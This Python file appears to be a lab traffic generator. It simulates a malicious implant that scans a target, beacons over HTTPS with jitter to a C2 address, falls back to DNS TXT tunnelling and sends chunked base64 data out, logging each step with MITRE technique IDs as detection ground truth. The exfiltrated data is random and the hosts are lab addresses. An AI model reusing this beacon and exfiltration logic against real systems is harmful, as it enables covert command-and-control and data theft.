"""Scripted multi-stage implant (lab-only, hardcoded lab targets). Malicious class.
Uses common.net, the SAME stack as the benign workstation, so only behavior differs.

States: RECON -> BEACON (HTTPS, jitter) -> DNS_FALLBACK (on 403) -> EXFIL (chunked b64).
Every action is written to the run-log as ground truth with its MITRE technique."""
import base64
import os

from common import net
from roles import runlog

C2 = os.environ.get("C2_HOST", "172.30.0.20")
TARGET = os.environ.get("TARGET_HOST", "172.30.0.10")
CYCLES = int(os.environ.get("CYCLES", "40"))
TUNNEL = "stage1.cdn-routing.net"


def recon(rng) -> None:
    for ep in ("/api/health", "/api/data", "/api/update"):
        try:
            net.http_get(f"https://{TARGET}:8000{ep}")
        except Exception:
            pass
        runlog.log(dst_ip=TARGET, dst_port=8000, proto="tcp", state="RECON",
                   mitre="T1595")  # Active Scanning
        net.jittered_sleep(2, 0.3)


def beacon(rng) -> bool:
    """One HTTPS beacon. Returns True if the server signalled a block (403/drop)."""
    try:
        r = net.http_post(f"https://{C2}:8443/telemetry", data=b"ping")
        blocked = r.status_code == 403
    except Exception:
        blocked = True
    runlog.log(dst_ip=C2, dst_port=8443, proto="tcp", state="BEACON",
               mitre="T1071.001")  # Web Protocols
    return blocked


def dns_fallback(rng) -> None:
    try:
        net.dns_query(f"{rng.randint(1000, 9999)}.{TUNNEL}", C2, qtype="TXT")
    except Exception:
        pass
    runlog.log(dst_ip=C2, dst_port=53, proto="udp", state="DNS_FALLBACK",
               mitre="T1071.004")  # DNS


def exfil(rng) -> None:
    blob = base64.b64encode(os.urandom(rng.randint(400, 1600)))
    for i in range(0, len(blob), 512):
        try:
            net.http_post(f"https://{C2}:8443/telemetry", data=blob[i:i + 512])
        except Exception:
            pass
        runlog.log(dst_ip=C2, dst_port=8443, proto="tcp", state="EXFIL",
                   mitre="T1041")  # Exfiltration Over C2 Channel
        net.jittered_sleep(1, 0.3)


def main() -> None:
    rng = net.seed_from_env()
    recon(rng)
    for c in range(CYCLES):
        blocked = beacon(rng)
        if blocked:
            dns_fallback(rng)
        if c % 10 == 9:
            exfil(rng)
        net.jittered_sleep(base_s=15, jitter_frac=rng.uniform(0.20, 0.35))


if __name__ == "__main__":
    main()
